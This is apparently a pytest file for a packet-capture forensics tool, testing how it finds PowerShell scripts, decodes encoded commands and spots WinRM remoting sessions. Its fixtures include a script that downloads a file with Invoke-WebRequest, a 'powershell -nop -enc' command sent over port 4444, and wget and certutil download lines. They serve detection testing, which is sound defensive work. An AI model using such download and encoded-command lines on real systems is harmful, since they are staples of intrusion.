"""--powershell: scripts with their hash and what they do, command lines with
what an encoded one hides, remoting sessions -- each found by another report
that tells of it."""

from __future__ import annotations

import base64
import hashlib

from ot_talk import CLIENT, DEVICE, save, tcp
from test_winrm_forensics import _ntlm

from pcapper.powershell import analyze_powershell
from pcapper.reporting import render_powershell_summary
from pcapper.threats import analyze_threats

SERVER = "93.184.216.34"
SCRIPT = b"$when = Get-Date\r\nWrite-Host $when\r\nInvoke-WebRequest http://93.184.216.34/list.txt -OutFile list.txt\r\n"


def _download(content: bytes, name: str = "a.ps1", kind: str = "text/plain", **how) -> list:
    return tcp(80, [("c", f"GET /{name} HTTP/1.1\r\nHost: {SERVER}\r\n\r\n".encode()),
                    ("d", f"HTTP/1.1 200 OK\r\nContent-Type: {kind}\r\nContent-Length: {len(content)}\r\n\r\n".encode() + content)],
               device=SERVER, **how)


def _run(tmp_path, *talks, **names):
    return analyze_powershell(save(tmp_path, *talks, **names), show_status=False)


def test_a_script_with_its_hash_and_what_it_does(tmp_path) -> None:
    summary = _run(tmp_path, _download(SCRIPT))
    script, = summary.scripts
    assert (script.name, script.src, script.dst, script.packet, script.whole) == ("a.ps1", SERVER, CLIENT, 5, True)
    assert script.sha256 == hashlib.sha256(SCRIPT).hexdigest()
    assert script.does == ["downloads"]
    assert not summary.commands  # its lines are its code, not another command
    assert {(item["severity"], item["summary"], item["from"]) for item in summary.detections} == {
        ("warning", "Script or macro received from a public host", "Files"), ("high", "Download command", "Commands")}
    text = render_powershell_summary(summary)
    assert script.sha256 in text and "1 script" in text


def test_the_findings_are_told_once_among_all(tmp_path) -> None:
    path = save(tmp_path, _download(SCRIPT))
    assert not [row for row in analyze_threats(path, show_status=False).detections if row["source"] == "PowerShell"]
    assert [row["source"] for row in analyze_threats(path, show_status=False).detections if row["summary"] == "Download command"] == ["Commands"]


def test_an_encoded_command_is_shown_with_what_it_hides(tmp_path) -> None:
    hidden = "Get-Date; " + "Write-Host 'a long line of plain text' ; " * 4
    line = "powershell -nop -enc " + base64.b64encode(hidden.encode("utf-16-le")).decode()
    summary = _run(tmp_path, tcp(4444, [("d", line.encode() + b"\r\n")]))
    command, = summary.commands
    assert (command.src, command.dst, command.decoded) == (DEVICE, CLIENT, hidden.strip())
    text = render_powershell_summary(summary)
    assert "decoded: Get-Date; Write-Host" in text
    assert line[:100] not in text and hidden.strip() not in text  # no more than its start


def test_remoting_sessions_come_from_winrm(tmp_path) -> None:
    summary = _run(tmp_path, tcp(5985, _ntlm("ann")))
    row, = summary.sessions
    assert (row.account, row.powershell) == ("LAB\\ann", "5.1.14393.206")
    assert not summary.detections
    assert "1 remoting session" in render_powershell_summary(summary)
    many = [tcp(5985, _ntlm("ann"), device=f"10.0.1.{n}", sport=41000 + n) for n in range(1, 13)]
    item, = _run(tmp_path, *many, name="many.pcap").detections
    assert (item["severity"], item["attack"], item["src"]) == ("warning", "T1021.006", CLIENT) and item["from"]


def test_the_word_alone_is_no_powershell(tmp_path) -> None:
    page = b"<html><a href='/powershell/docs'>PowerShell</a> powershell is a shell <code>powershell -File x.ps1</code></html>"
    summary = _run(tmp_path, _download(page, "index.html", "text/html"), tcp(25, [("c", b"see the powershell folder\r\n")], sport=41000))
    assert not (summary.scripts or summary.commands or summary.sessions or summary.detections)
    assert "no PowerShell script, command line or remoting session in this capture" in render_powershell_summary(summary)


def test_commands_of_other_shells_are_left_out(tmp_path) -> None:
    said = [("d", b"wget http://93.184.216.34/a.sh -O /tmp/a.sh\r\n"), ("d", b"certutil -urlcache -f http://93.184.216.34/a.txt a.txt\r\n")]
    assert not _run(tmp_path, tcp(4444, said)).commands
